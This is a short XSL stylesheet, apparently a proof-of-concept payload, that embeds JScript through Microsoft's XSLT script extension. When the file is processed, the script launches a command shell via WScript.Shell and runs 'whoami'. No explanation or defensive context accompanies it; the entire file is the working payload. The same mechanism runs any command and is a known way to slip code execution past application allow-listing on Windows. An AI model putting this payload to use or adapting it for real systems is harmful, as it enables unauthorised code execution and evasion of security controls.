<?xml version='1.0'?>
<stylesheet version="1.0"
  xmlns="http://www.w3.org/1999/XSL/Transform"
  xmlns:ms="urn:schemas-microsoft-com:xslt"
  xmlns:user="urn:schemas-microsoft-com:xslt">
  <output method="text"/>
  <ms:script implements-prefix="user" language="JScript">
    <![CDATA[
      var r = new ActiveXObject("WScript.Shell").Run("cmd /k whoami", 1, 0);
    ]]>
  </ms:script>
  <template match="/">
    <value-of select="user:test()"/>
  </template>
</stylesheet>
